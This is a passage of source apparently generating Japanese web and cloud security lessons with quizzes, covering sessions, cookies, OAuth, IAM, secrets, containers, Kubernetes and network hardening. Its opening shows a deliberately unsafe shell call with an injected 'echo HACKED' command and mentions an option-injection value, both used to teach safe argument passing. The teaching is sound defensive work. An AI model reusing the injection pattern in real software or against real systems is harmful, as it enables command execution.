console.log(execSync(`echo ${name}`).toString().trim().split("\n"));

// ○ 引数を配列で渡す（シェルを通さない）
console.log(execFileSync("echo", [name]).toString().trim());

// ○ - で始まる値は -- の後ろに置く（オプションとして解釈させない）
//   execFileSync("git", ["log", "--", branch])''',
  out="[ 'hello', 'HACKED' ]\nhello; echo HACKED\n",
  quiz=[
    Q("<code>exec(`git log ${branch}`)</code> の安全な書き換えは？", ["execFile(\"git\", [\"log\", \"--\", branch])", "exec(`git log '${branch}'`)", "exec(`git log ${branch.trim()}`)", "spawn(`git log ${branch}`, { shell: true })"],
      "クォートで囲んでも、値の中の ' で抜けられる。"),
    Q("<code>execFile</code> で <code>;</code> が効かない理由は？", ["シェルを通さず、プログラムに引数として直接渡すから", ";を削除するから", "Windows 専用だから", "エスケープするから"],
      "; や | や $() はシェルの機能。"),
    Q("引数の値が <code>--upload-pack=...</code> だった場合の危険は？", ["オプションとして解釈され、意図しない動作をする", "危険はない", "エラーになるだけ", "シェルが実行される"],
      "<code>--</code> で「ここから後ろはオプションではない」と区切る。"),
  ])

L(id=15, title="エラー・ログと情報漏えい", goal="詳しい情報は内側だけに",
  points=[
    "エラーの詳細（スタックトレース・SQL・ファイルのパス・ライブラリのバージョン）を利用者に返さない。攻撃の手がかりになる。",
    "利用者には汎用のメッセージと<b>リクエスト ID</b>。詳細はログに残し、ID で検索できるようにする。",
    "ログイン失敗は「メールアドレスまたはパスワードが違います」とまとめる。どちらが違うかを教えると、登録済みのアドレスを調べられる（アカウントの列挙）。",
    "<code>NODE_ENV=production</code> を忘れない。Express は development のとき、エラーページにスタックトレースを出す。"
  ],
  lang="ts",
  code=r'''import express from "express";
import type { Request, Response, NextFunction } from "express";
import { randomUUID } from "node:crypto";

const app = express();

app.use((req, res, next) => {
  res.locals.reqId = randomUUID();
  res.set("X-Request-Id", res.locals.reqId);
  next();
});

// ✗ 危ない
// res.status(500).json({ error: err.message, stack: err.stack });

// ○ 利用者には ID だけ、詳細はログへ
app.use((err: Error, _req: Request, res: Response, _next: NextFunction) => {
  console.error(JSON.stringify({ reqId: res.locals.reqId, msg: err.message, stack: err.stack }));
  res.status(500).json({ error: "internal error", requestId: res.locals.reqId });
});

// ○ ログイン失敗は理由を分けない
// res.status(401).json({ error: "メールアドレスまたはパスワードが違います" });''',
  quiz=[
    Q("「このメールアドレスは登録されていません」と返す問題は？", ["登録済みのメールアドレスを調べられてしまう（アカウントの列挙）", "問題ない", "XSS になる", "CSRF になる"],
      "パスワード再設定の画面も、「登録されていれば送りました」と同じ返事にする。"),
    Q("問い合わせのとき、エラーの原因を調べられるようにするには？", ["リクエスト ID をレスポンスとログの両方に出す", "スタックトレースを画面に出す", "SQL を画面に出す", "エラーを全部無視する"],
      "利用者は ID を伝えるだけでよく、詳細は漏れない。"),
    Q("<code>X-Powered-By: Express</code> を消す理由は？", ["使っている技術を教えず、既知の脆弱性を探されにくくする", "速くなる", "CORS のため", "ログを減らすため"],
      "これだけで安全になるわけではないが、手がかりを減らす。"),
  ])

# ───────────────────────── 認証と認可 ─────────────────────────
L(id=16, title="セッションと JWT", goal="それぞれの落とし穴",
  points=[
    "<b>セッション</b>：サーバーがランダムな ID を発行し、中身はサーバー（Redis など）に置く。<b>すぐに無効にできる</b>（ログアウト・強制ログアウト）。",
    "<b>JWT</b>：中身（ユーザー ID・期限）を署名付きでクライアントに持たせる。サーバーは状態を持たなくてよいが、<b>期限まで取り消しにくい</b>。",
    "JWT の中身は Base64URL で<b>誰でも読める</b>。暗号化ではないので、秘密の情報は入れない。",
    "ブラウザのログインなら、HttpOnly Cookie のセッションが無難。JWT は短い期限（5〜15 分）＋リフレッシュトークン、サービス間の通信、などで使う。"
  ],
  lang="ts", run=True,
  code=r'''// JWT の中身は誰でも読める（署名の検証は別）
const jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiI0MiIsInJvbGUiOiJ1c2VyIiwiZXhwIjoxODAwMDAwMDAwfQ.sig";
const [, payload] = jwt.split(".");
console.log(JSON.parse(Buffer.from(payload, "base64url").toString()));

// セッション：ID だけを渡し、中身はサーバー側
const sessions = new Map<string, { userId: number }>();
sessions.set("f3a9...", { userId: 42 });
sessions.delete("f3a9..."); // ログアウトすれば、その場で使えなくなる
console.log(sessions.size);''',
  out="{ sub: '42', role: 'user', exp: 1800000000 }\n0\n",
  quiz=[
    Q("JWT の payload にパスワードのハッシュを入れると？", ["誰でも Base64URL をデコードして読めてしまう", "署名で暗号化されるので安全", "サーバーしか読めない", "期限が切れると消える"],
      "署名は改ざんを防ぐだけで、中身を隠さない。"),
    Q("盗まれたトークンを、すぐに使えなくしたい。向いているのは？", ["サーバー側のセッション（削除すればすぐ無効）", "期限 30 日の JWT", "localStorage に保存した JWT", "どちらも同じ"],
      "JWT で同じことをするには、拒否リストを持つ必要があり、結局サーバーに状態ができる。"),
    Q("JWT を使うときの期限の目安は？", ["アクセストークンは短く（5〜15 分）、リフレッシュトークンで更新する", "1 年", "無期限", "1 秒"],
      "盗まれたときの被害の時間を短くする。"),
  ])

L(id=17, title="Cookie の属性", goal="HttpOnly・Secure・SameSite・Path",
  points=[
    "<code>HttpOnly</code>：JavaScript（<code>document.cookie</code>）から読めない。XSS でセッションを盗まれにくくする。",
    "<code>Secure</code>：HTTPS のときだけ送る。<code>SameSite=Lax</code>（または <code>Strict</code>）：ほかのサイトからのリクエストに付けない（CSRF 対策）。",
    "<code>Max-Age</code> で期限を決める。<code>Domain</code> は付けない（付けるとサブドメインにも送られる）。",
    "名前に <code>__Host-</code> を付けると、ブラウザが「Secure・Path=/・Domain なし」を強制する。ログイン後はセッション ID を<b>作り直す</b>（セッション固定攻撃の対策）。"
  ],
  lang="sh",
  code=r'''# ✗ 危ない：JS から読める・HTTP でも送る・サブドメインにも送る
Set-Cookie: sid=8f2c...; Domain=example.com

# ○ 推奨
Set-Cookie: __Host-sid=8f2c...; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600

# ログアウト：期限を過去にして消す
Set-Cookie: __Host-sid=; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=0

# ログイン成功時の流れ
# 1. 古いセッション ID を捨てる
# 2. 新しいランダムな ID を発行する（ログイン前の ID を使い続けない）''',
  quiz=[
    Q("<code>HttpOnly</code> が防ぐのは？", ["XSS のスクリプトが document.cookie でセッション ID を読み出すこと", "CSRF", "SQL インジェクション", "盗み見"],
      "XSS そのものは防げないが、セッションを持ち出されにくくなる。"),
    Q("<code>Domain=example.com</code> を付けると？", ["blog.example.com など、すべてのサブドメインにも送られる", "example.com だけに送られる", "HTTPS だけで送られる", "JS から読めなくなる"],
      "付けなければ、発行したホストだけに送られる。"),
    Q("ログインに成功したら、セッション ID はどうする？", ["新しく作り直す", "ログイン前のものを使い続ける", "ユーザー ID にする", "URL に入れる"],
      "攻撃者が先に仕込んだ ID のままだと、ログイン後のセッションを乗っ取られる（セッション固定）。"),
  ])

L(id=18, title="OAuth 2.0 と OIDC", goal="「Google でログイン」の仕組みと PKCE",
  points=[
    "<b>OAuth 2.0</b> は「アプリに権限を渡す」仕組み、<b>OIDC</b> はその上に「誰がログインしたか（ID トークン）」を足したもの。ログインに使うのは OIDC。",
    "Web・スマホアプリでは <b>Authorization Code フロー + PKCE</b>。昔の Implicit フロー（URL にトークンを載せる）は使わない。",
    "<b>PKCE</b>：最初にランダムな <code>code_verifier</code> を作り、そのハッシュ（<code>code_challenge</code>）を送る。認可コードを盗まれても、verifier がないとトークンに交換できない。",
    "<code>state</code> で CSRF を防ぐ。<code>redirect_uri</code> は完全一致で登録する。ID トークンは署名・<code>iss</code>・<code>aud</code>・<code>exp</code>・<code>nonce</code> を検証する（ライブラリに任せる）。"
  ],
  lang="ts", run=True,
  code=r'''import { randomBytes, createHash } from "node:crypto";

// PKCE：verifier は手元に残し、challenge だけを送る
const verifier = randomBytes(32).toString("base64url");
const challenge = createHash("sha256").update(verifier).digest("base64url");
const state = randomBytes(16).toString("base64url"); // セッションに保存しておく

const url = new URL("https://accounts.example.com/authorize");
url.search = new URLSearchParams({
  response_type: "code",
  client_id: "todo-web",
  redirect_uri: "https://todo.example.com/callback",
  scope: "openid email",
  state,
  code_challenge: challenge,
  code_challenge_method: "S256",
}).toString();
console.log(url.searchParams.get("code_challenge_method"));
console.log(url.toString().includes(verifier)); // verifier は送らない

// コールバックでは
// 1. 受け取った state がセッションのものと一致するか
// 2. code と verifier をトークンエンドポイントに送って交換する''',
  out="S256\nfalse\n",
  quiz=[
    Q("PKCE の <code>code_verifier</code> を最初のリクエストで送らない理由は？", ["認可コードを盗まれても、verifier を知らないとトークンに交換できないようにするため", "長すぎるから", "暗号化されていないから", "送ってもよい"],
      "最初に送るのはハッシュ（challenge）だけ。"),
    Q("<code>state</code> の役割は？", ["自分が始めたログインの戻りかを確認し、CSRF を防ぐ", "ユーザー ID を渡す", "トークンの期限", "画面の状態を保存する"],
      "攻撃者のアカウントでログインさせられる攻撃を防ぐ。"),
    Q("ログイン（本人確認）に使うのは？", ["OIDC の ID トークン", "OAuth のアクセストークンの中身", "認可コード", "client_secret"],
      "アクセストークンは API を呼ぶ権限のためのもので、ログインの証明ではない。"),
  ])

L(id=19, title="パスキーと多要素認証", goal="フィッシングに強い認証",
  points=[
    "<b>多要素認証</b>（MFA）：知っているもの（パスワード）＋持っているもの（スマホ）など。パスワードが漏れても、すぐには入られない。",
    "SMS のコードは SIM の乗っ取りに弱い。認証アプリの <b>TOTP</b> の方がよい。ただし TOTP も、偽サイトに入力させて中継するフィッシングには弱い。",
    "<b>パスキー</b>（WebAuthn）：端末の秘密鍵で署名する。署名にはサイトのドメインが含まれるので、<b>偽サイトでは使えない</b>（フィッシングに強い）。サーバーには公開鍵しか残らない。",
    "AWS のルートユーザー・管理者アカウント・GitHub は、必ず MFA（できればパスキーかハードウェアキー）。"
  ],
  lang="sh",
  code=r'''# 認証方法の強さ（フィッシングへの強さ）
パスワードだけ                 ✗ 漏れたら終わり
パスワード + SMS               △ SIM 乗っ取り・中継フィッシング
パスワード + TOTP（認証アプリ）  △ 中継フィッシング
パスキー / セキュリティキー       ○ ドメインに結び付いた署名

# パスキーの登録とログイン（WebAuthn）
登録:   ブラウザ → 端末で鍵ペアを作る → 公開鍵だけをサーバーに保存
ログイン: サーバーがランダムな challenge を送る
         → 端末が「challenge + ドメイン」に秘密鍵で署名
         → サーバーが公開鍵で検証
         ※ evil-example.com では、example.com の鍵が使われない''',
  quiz=[
    Q("パスキーがフィッシングに強い理由は？", ["署名がサイトのドメインに結び付いていて、偽ドメインでは鍵が使われないから", "パスワードが長いから", "SMS を使うから", "暗号が強いから"],
      "利用者が偽サイトだと気づかなくても、ブラウザと端末が守ってくれる。"),
    Q("パスキーを使うサイトの DB が漏れたら？", ["公開鍵しかないので、それだけではログインできない", "全員のパスワードが漏れる", "秘密鍵が漏れる", "TOTP の種が漏れる"],
      "サーバーに秘密を置かない設計。"),
    Q("TOTP（6 桁のコード）の弱点は？", ["偽サイトに入力させて、すぐに本物へ中継されると突破される", "オフラインでは使えない", "SIM を乗っ取られると突破される", "弱点はない"],
      "それでも SMS よりはよく、パスワードだけよりはずっとよい。"),
  ])

L(id=20, title="権限の設計（RBAC）", goal="ルートごとに必要な権限を宣言する",
  points=[
    "<b>RBAC</b>：ユーザーに役割（admin・editor・viewer）を付け、役割に権限を付ける。",
    "権限の確認は<b>サーバー側で、毎回</b>。画面でボタンを隠すだけでは、API を直接呼ばれる。",
    "<b>既定は拒否</b>：権限を宣言していないルートは通さない。確認を書き忘れたときに、開きっぱなしにならない。",
    "管理画面の操作は監査ログに残す。「自分の情報だけ」のような条件（ABAC）は、IDOR の回のように SQL の条件にも入れる。"
  ],
  lang="ts", run=True,
  code=r'''type Role = "admin" | "editor" | "viewer";
type Perm = "todo:read" | "todo:write" | "user:manage";

const PERMS: Record<Role, Perm[]> = {
  viewer: ["todo:read"],
  editor: ["todo:read", "todo:write"],
  admin: ["todo:read", "todo:write", "user:manage"],
};
const can = (role: Role, p: Perm) => PERMS[role].includes(p);

// ルートごとに必要な権限を宣言する。宣言がなければ拒否
const ROUTES: Record<string, Perm> = {
  "GET /todos": "todo:read",
  "POST /todos": "todo:write",
  "DELETE /users/:id": "user:manage",
};
function allowed(route: string, role: Role): boolean {
  const need = ROUTES[route];
  return need !== undefined && can(role, need); // 既定は拒否
}

console.log(allowed("POST /todos", "viewer"));
console.log(allowed("POST /todos", "editor"));
console.log(allowed("DELETE /users/:id", "editor"));
console.log(allowed("POST /export", "admin")); // 宣言を忘れたルート''',
  out="false\ntrue\nfalse\nfalse\n",
  quiz=[
    Q("管理者以外にはボタンを表示しない。これで十分？", ["不十分。API を直接呼ばれるので、サーバーで確認する", "十分", "CSS で隠せば十分", "JS を難読化すれば十分"],
      "画面の制御は使いやすさのため。守るのはサーバー。"),
    Q("「既定は拒否」の利点は？", ["権限の確認を書き忘れたルートが、開きっぱなしにならない", "速い", "コードが短い", "admin が何でもできる"],
      "この例では /export が宣言されていないので、admin でも拒否される。"),
    Q("<code>allowed(\"POST /todos\", \"viewer\")</code> は？", ["false", "true", "undefined", "エラー"],
      "viewer は todo:read しか持っていない。"),
  ])

L(id=21, title="ブルートフォースとレート制限", goal="総当たり・リスト型攻撃を遅くする",
  points=[
    "<b>総当たり</b>（1 人に大量のパスワード）と、<b>リスト型攻撃</b>（ほかで漏れたメールとパスワードの組を大量に試す）がある。後者の方が多い。",
    "対策：IP ごとと、アカウントごとの<b>レート制限</b>。失敗が続いたら遅らせる・CAPTCHA・MFA を求める。",
    "アカウントを完全にロックすると、攻撃者が他人をロックできてしまう（嫌がらせ）。一時的に遅らせる方が無難。",
    "429 Too Many Requests と <code>Retry-After</code> を返す。プロキシの後ろでは、本当のクライアントの IP の取り方に注意（ハンズオンで作る）。"
  ],
  lang="ts", run=True,
  code=r'''// 失敗の回数で待ち時間を増やす（指数的に、上限つき）
function delayMs(failures: number): number {
  if (failures < 5) return 0;
  return Math.min(2 ** (failures - 5) * 1000, 15 * 60 * 1000);
}
console.log([3, 5, 6, 8, 30].map(delayMs));

// キーは「アカウント」と「IP」の両方で数える
const failures = new Map<string, number>();
function fail(email: string, ip: string) {
  for (const k of [`acct:${email}`, `ip:${ip}`]) failures.set(k, (failures.get(k) ?? 0) + 1);
}
fail("a@example.com", "203.0.113.5");
fail("b@example.com", "203.0.113.5");
console.log(failures.get("ip:203.0.113.5")); // 同じ IP から別々のアカウント''',
  out="[ 0, 1000, 2000, 8000, 900000 ]\n2\n",
  quiz=[
    Q("リスト型攻撃（漏れたメールとパスワードの組を試す）で、アカウントごとの回数制限だけだと？", ["1 アカウントにつき 1〜2 回しか試さないので、制限にかからない", "必ず防げる", "IP が変わらない", "パスワードが漏れない"],
      "IP ごとの制限、漏えい済みパスワードの拒否、MFA を組み合わせる。"),
    Q("失敗 5 回で永久にロックする設計の問題は？", ["攻撃者が他人のアカウントをわざとロックできる", "問題ない", "攻撃が速くなる", "パスワードが漏れる"],
      "一時的に遅らせる・追加の確認を求める方がよい。"),
    Q("<code>delayMs(30)</code> が 900000 になるのは？", ["上限の 15 分で止めているから", "2 の 25 乗だから", "エラーだから", "30 × 30000 だから"],
      "Math.min で上限を付けている。"),
  ])

# ───────────────────────── クラウドとインフラ ─────────────────────────
L(id=22, title="IAM の最小権限", goal="必要な操作・必要なリソースだけ",
  points=[
    "<b>最小権限</b>：仕事に必要な操作（Action）だけを、必要なリソース（Resource）だけに許可する。<code>\"Action\": \"*\"</code> や <code>\"Resource\": \"*\"</code> は避ける。",
    "人には IAM ユーザーのアクセスキーを配らず、<b>IAM Identity Center（SSO）</b>で一時的な認証情報を使う。アプリには IAM ロール（ECS タスクロールなど）。",
    "<b>Condition</b> でさらに絞れる（特定の VPC エンドポイントからだけ、MFA 済みのときだけ、など）。",
    "IAM Access Analyzer で、使われていない権限や外部に公開されたリソースを見つける。"
  ],
  lang="json",
  code=r'''{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "ReadWriteOwnBucketPrefix",
      "Effect": "Allow",
      "Action": ["s3:GetObject", "s3:PutObject"],
      "Resource": "arn:aws:s3:::todo-uploads-prod/attachments/*"
    },
    {
      "Sid": "ReadDbSecret",
      "Effect": "Allow",
      "Action": "secretsmanager:GetSecretValue",
      "Resource": "arn:aws:secretsmanager:ap-northeast-1:123456789012:secret:todo/prod/db-*"
    }
  ]
}''',
  quiz=[
    Q("このポリシーを持つアプリができないのは？", ["s3:DeleteObject で添付ファイルを消す", "attachments/ 以下のファイルを読む", "attachments/ 以下にファイルを書く", "DB のシークレットを読む"],
      "Action に書いていない操作は、既定で拒否される。"),
    Q("開発者が AWS を操作するときの推奨は？", ["IAM Identity Center（SSO）で一時的な認証情報を使う", "IAM ユーザーのアクセスキーを ~/.aws に置く", "ルートユーザーを共有する", "アクセスキーを Slack で共有する"],
      "長期のアクセスキーは漏れやすく、漏れたときの被害が大きい。"),
    Q("<code>secret:todo/prod/db-*</code> の末尾の <code>-*</code> は？", ["Secrets Manager が ARN の末尾に付けるランダムな 6 文字に対応するため", "全部のシークレット", "バージョン番号", "リージョン"],
      "シークレットの ARN は名前の後に -AbCdEf のような文字が付く。"),
  ])

L(id=23, title="シークレットの管理", goal="コード・イメージ・ログに秘密を置かない",
  points=[
    "DB のパスワードや API キーを<b>コードに書かない</b>。Git の履歴に一度でも入ると、消しても残る（漏れたら必ず<b>キーを無効にして作り直す</b>）。",
    "置き場所は <b>Secrets Manager</b> や SSM Parameter Store。ECS ならタスク定義の <code>secrets</code> で環境変数として渡す。",
    "Docker イメージに入れない（<code>ENV</code>・<code>COPY .env</code>）。イメージを持っている人なら誰でも取り出せる。",
    "push の前に止める仕組み：gitleaks などのスキャナ、GitHub の Push Protection（ハンズオンでスキャナを作る）。"
  ],
  lang="json",
  code=r'''{
  "family": "todo-api",
  "taskRoleArn": "arn:aws:iam::123456789012:role/todo-api-task",
  "executionRoleArn": "arn:aws:iam::123456789012:role/todo-api-exec",
  "containerDefinitions": [
    {
      "name": "api",
      "image": "123456789012.dkr.ecr.ap-northeast-1.amazonaws.com/todo-api:1.4.2",
      "environment": [
        { "name": "NODE_ENV", "value": "production" }
      ],
      "secrets": [
        {
          "name": "DATABASE_URL",
          "valueFrom": "arn:aws:secretsmanager:ap-northeast-1:123456789012:secret:todo/prod/db-AbCdEf"
        }
      ]
    }
  ]
}''',
  quiz=[
    Q("AWS のアクセスキーを Git に push してしまった。最初にやることは？", ["そのキーを無効にして、新しいキーを作る", "コミットを消して force push する", "リポジトリを private にする", "何もしない"],
      "公開リポジトリのキーは、数分で自動的に見つけられて使われることがある。履歴の掃除はその後。"),
    Q("<code>secrets</code> の値を Secrets Manager から取り出す権限が必要なのは？", ["実行ロール（executionRoleArn）", "タスクロール（taskRoleArn）", "開発者の IAM ユーザー", "ECR"],
      "コンテナの起動前に ECS が取り出す。アプリが実行中に AWS の API を呼ぶ権限はタスクロール。"),
    Q("<code>ENV DB_PASSWORD=...</code> を Dockerfile に書く問題は？", ["イメージの中に残り、イメージを pull できる人なら誰でも読める", "問題ない", "ビルドが遅くなる", "環境変数が使えない"],
      "<code>docker history</code> や <code>docker inspect</code> で見える。"),
  ])

L(id=24, title="S3 の公開事故", goal="ブロックパブリックアクセスと署名付き URL",
  points=[
    "S3 の情報漏えいの多くは、バケットやオブジェクトを<b>公開設定にしてしまった</b>ことが原因。",
    "アカウントとバケットの両方で <b>Block Public Access</b> をすべて有効にする。公開したい静的ファイルは CloudFront + OAC で配る（バケット自体は非公開のまま）。",
    "利用者に一時的にファイルを渡すときは<b>署名付き URL</b>（期限つき）。",
    "暗号化（SSE-S3 / SSE-KMS）は今は既定で有効。バージョニングで、消されたり上書きされたりしても戻せるようにする。"
  ],
  lang="hcl",
  code=r'''resource "aws_s3_bucket" "uploads" {
  bucket = "todo-uploads-prod"
}

resource "aws_s3_bucket_public_access_block" "uploads" {
  bucket                  = aws_s3_bucket.uploads.id
  block_public_acls       = true
  block_public_policy     = true
  ignore_public_acls      = true
  restrict_public_buckets = true
}

resource "aws_s3_bucket_versioning" "uploads" {
  bucket = aws_s3_bucket.uploads.id
  versioning_configuration {
    status = "Enabled"
  }
}

# アプリでは、ダウンロードのたびに期限 5 分の署名付き URL を作る
#   getSignedUrl(s3, new GetObjectCommand({ Bucket, Key }), { expiresIn: 300 })''',
  quiz=[
    Q("画像を Web サイトで公開したい。推奨は？", ["バケットは非公開のまま、CloudFront + OAC で配る", "バケットを公開設定にする", "オブジェクトごとに public-read の ACL を付ける", "IAM ユーザーのキーをフロントに埋める"],
      "OAC（Origin Access Control）で、CloudFront だけがバケットを読める。"),
    Q("ログイン中のユーザーにだけ請求書の PDF を渡すには？", ["認可を確認してから、期限の短い署名付き URL を発行する", "バケットを公開して URL を推測しにくくする", "PDF を Base64 にしてメールで送る", "パスワード付き ZIP にする"],
      "URL は漏れうるので、期限は短く。"),
    Q("バージョニングを有効にする理由は？", ["誤って（または攻撃で）消されたり上書きされたりしても、前の版に戻せる", "速くなる", "安くなる", "公開されなくなる"],
      "ランサムウェア対策には、Object Lock も組み合わせる。"),
  ])

L(id=25, title="コンテナのセキュリティ", goal="root で動かさない・小さく・スキャンする",
  points=[
    "コンテナの中でも <b>root で動かさない</b>（<code>USER node</code>）。穴を突かれたときの被害が小さくなる。",
    "ベースイメージは小さく（<code>-slim</code>、distroless）。入っているものが少ないほど、脆弱性も少ない。",
    "イメージを<b>スキャン</b>する（ECR のスキャン、Trivy）。CI で HIGH・CRITICAL があれば止める。",
    "読み取り専用のファイルシステム、不要な Linux の権限（capabilities）を外す、などは K8s やタスク定義で設定する（次の回）。"
  ],
  lang="dockerfile",
  code=r'''# ビルド用
FROM node:22-slim AS build
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY . .
RUN npm run build && npm prune --omit=dev

# 実行用（小さく、root 以外で）
FROM gcr.io/distroless/nodejs22-debian12
WORKDIR /app
COPY --from=build --chown=1000:1000 /app/node_modules ./node_modules
COPY --from=build --chown=1000:1000 /app/dist ./dist
USER 1000
EXPOSE 3000
CMD ["dist/server.js"]''',
  quiz=[
    Q("distroless イメージの特徴は？", ["シェルやパッケージマネージャが入っておらず、攻撃に使える道具が少ない", "何でも入っていて便利", "Windows 用", "root でしか動かない"],
      "その代わり、docker exec で中に入って調べるのは難しい。"),
    Q("<code>USER 1000</code> を指定する理由は？", ["アプリが乗っ取られても root の権限を持たせないため", "速くなるから", "ポート 3000 を使うため", "npm ci のため"],
      "1024 番未満のポートを使わなければ、root は不要。"),
    Q("CI でイメージのスキャンに HIGH の脆弱性が見つかったら？", ["ベースイメージや依存を更新する。対応できない場合は理由を記録して一時的に除外する", "スキャンを止める", "そのままデプロイする", "イメージのタグを変える"],
      "無視のリストには期限と理由を付ける。"),
  ])

L(id=26, title="Kubernetes のセキュリティ", goal="securityContext・NetworkPolicy・RBAC",
  points=[
    "<b>securityContext</b>：root で動かさない、ファイルシステムを読み取り専用、権限昇格を禁止、capabilities をすべて外す。",
    "<b>NetworkPolicy</b>：既定ではすべての Pod が互いに通信できる。「api には ingress-nginx からだけ」のように絞る。",
    "<b>RBAC</b>：ServiceAccount の権限は最小に。アプリに K8s の API の権限は普通いらない（<code>automountServiceAccountToken: false</code>）。",
    "Namespace に <b>Pod Security Admission</b> の <code>restricted</code> ラベルを付けると、この回の設定を満たさない Pod を拒否できる。"
  ],
  lang="yaml",
  code=r'''apiVersion: v1
kind: Pod
metadata:
  name: api
  namespace: todo
  labels:
    app: api
spec:
  automountServiceAccountToken: false
  securityContext:
    runAsNonRoot: true
    runAsUser: 1000
    seccompProfile:
      type: RuntimeDefault
  containers:
    - name: api
      image: ghcr.io/example/todo-api:1.4.2
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: api-ingress
  namespace: todo
spec:
  podSelector:
    matchLabels:
      app: api
  policyTypes: ["Ingress"]
  ingress:
    - from:
        - namespaceSelector:
            matchLabels:
              kubernetes.io/metadata.name: ingress-nginx
      ports:
        - port: 3000''',
  quiz=[
    Q("この NetworkPolicy があるとき、同じ namespace の別の Pod から api:3000 へは？", ["つながらない（ingress-nginx の namespace からだけ許可）", "つながる", "ポートが違えばつながる", "DNS で拒否される"],
      "Ingress を選んだ Pod には、許可したものしか入れなくなる。"),
    Q("<code>readOnlyRootFilesystem: true</code> で一時ファイルを書きたいときは？", ["emptyDir のボリュームを /tmp などにマウントする", "root で動かす", "諦める", "イメージに書く"],
      "書ける場所を限定する。"),
    Q("<code>automountServiceAccountToken: false</code> の理由は？", ["乗っ取られた Pod から、K8s の API を使われないようにする", "起動を速くする", "ログを減らす", "イメージを小さくする"],
      "K8s の API を使わないアプリには、トークン自体を渡さない。"),
  ])

L(id=27, title="Terraform の静的解析", goal="デプロイ前に設定ミスを見つける",
  points=[
    "<b>checkov</b>・<b>tfsec</b>（Trivy に統合）は、Terraform のコードを読んで「S3 が公開されている」「SG が全開」などを指摘する。",
    "CI の <code>terraform plan</code> の前に走らせて、PR の段階で止める。",
    "例外にするときは、コードにコメントで理由を書く（<code>#checkov:skip=CKV_AWS_...:理由</code>）。理由のない例外は残さない。",
    "AWS Config や Security Hub で、デプロイ後の設定も見張る（コードの外で手で変えられた場合）。"
  ],
  lang="yaml",
  code=r'''# .github/workflows/terraform.yml（抜粋）
name: terraform
on:
  pull_request:
    paths: ["infra/**"]
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: bridgecrewio/checkov-action@v12
        with:
          directory: infra
          framework: terraform
          soft_fail: false
# 指摘の例
#   FAILED: CKV_AWS_260 "Ensure no security groups allow ingress from 0.0.0.0/0 to port 80"
#   FAILED: CKV2_AWS_6  "Ensure that S3 bucket has a Public Access block"''',
  quiz=[
    Q("checkov で見つけられるのは？", ["S3 のパブリックアクセスブロックが設定されていない", "アプリの SQL インジェクション", "本番のメモリ不足", "DNS の伝播"],
      "インフラのコードの設定ミスが対象。"),
    Q("<code>soft_fail: false</code> の意味は？", ["指摘があればジョブを失敗させ、マージを止める", "指摘を無視する", "警告だけ出す", "自動で直す"],
      "導入直後は true で様子を見て、直してから false にする方法もある。"),
    Q("手で AWS コンソールから変えた設定に気づくには？", ["AWS Config・Security Hub や、定期的な terraform plan で差分を見る", "checkov", "npm audit", "気づけない"],
      "静的解析はコードしか見ない。"),
  ])

L(id=28, title="ネットワークの守り", goal="セキュリティグループ・プライベートサブネット・WAF",
  points=[
    "DB はプライベートサブネットに置き、インターネットから届かないようにする。",
    "セキュリティグループは<b>IP ではなく SG を参照</b>して許可する（「DB には API の SG からだけ」）。",
    "<code>0.0.0.0/0</code> から開けてよいのは ALB の 443（と 80 のリダイレクト）くらい。SSH の 22 を開けない（SSM Session Manager を使う）。",
    "<b>WAF</b>（ALB や CloudFront に付ける）：既知の攻撃パターン（マネージドルール）、レート制限、国の制限。アプリの対策の代わりではなく、追加の層。"
  ],
  lang="hcl",
  code=r'''resource "aws_security_group" "alb" {
  name   = "todo-alb"
  vpc_id = var.vpc_id
  ingress {
    from_port   = 443
    to_port     = 443
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}

resource "aws_security_group" "api" {
  name   = "todo-api"
  vpc_id = var.vpc_id
  ingress {
    from_port       = 3000
    to_port         = 3000
    protocol        = "tcp"
    security_groups = [aws_security_group.alb.id] # ALB からだけ
  }
}

resource "aws_security_group" "db" {
  name   = "todo-db"
  vpc_id = var.vpc_id
  ingress {
    from_port       = 5432
    to_port         = 5432
    protocol        = "tcp"
    security_groups = [aws_security_group.api.id] # API からだけ
  }
}''',
  quiz=[
    Q("この構成で、インターネットから DB の 5432 番には？", ["届かない（API の SG からだけ許可）", "届く", "ALB 経由で届く", "IPv6 なら届く"],
      "SG の参照で、通り道を ALB → API → DB に限定している。"),
    Q("サーバーに入って調べたいとき、22 番を開ける代わりに使うのは？", ["SSM Session Manager（ポートを開けず、IAM で制御・ログが残る）", "0.0.0.0/0 で 22 を開ける", "パスワード認証の SSH", "RDP"],
      "ECS なら ECS Exec。"),
    Q("WAF があれば、アプリの SQL インジェクション対策はいらない？", ["いる。WAF は回避されることがあり、追加の層にすぎない", "いらない", "WAF の方が確実", "CloudFront ならいらない"],
      "多層防御：一枚が破られても次で止める。"),
  ])

# ───────────────────────── サプライチェーンとCI ─────────────────────────
L(id=29, title="依存パッケージの脆弱性", goal="npm audit・Dependabot・lockfile",
  points=[
    "アプリのコードの大半は依存パッケージ。<code>npm audit</code> で既知の脆弱性を確認し、<b>Dependabot</b>（または Renovate）で更新の PR を自動で作る。",
    "<code>package-lock.json</code> をコミットし、CI では <code>npm ci</code>（lockfile 通りに入れる）。",
    "audit の結果は「実際に使われる経路か」で判断する。devDependencies だけの問題は優先度を下げてよいことが多い。",
    "直せない間接依存は <code>overrides</code> で安全なバージョンに固定できる。"
  ],
  lang="yaml",
  code=r'''# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    schedule:
      interval: weekly
    groups:
      minor-and-patch:              # 小さな更新はまとめて 1 つの PR に
        update-types: ["minor", "patch"]
    open-pull-requests-limit: 5
  - package-ecosystem: github-actions
    directory: /
    schedule:
      interval: weekly
  - package-ecosystem: docker
    directory: /
    schedule:
      interval: weekly
# 手元・CI での確認
#   npm audit --omit=dev --audit-level=high''',
  quiz=[
    Q("<code>npm audit --omit=dev --audit-level=high</code> の意味は？", ["本番の依存だけを対象に、high 以上があれば失敗する", "dev の依存だけを調べる", "自動で全部直す", "low 以上で失敗する"],
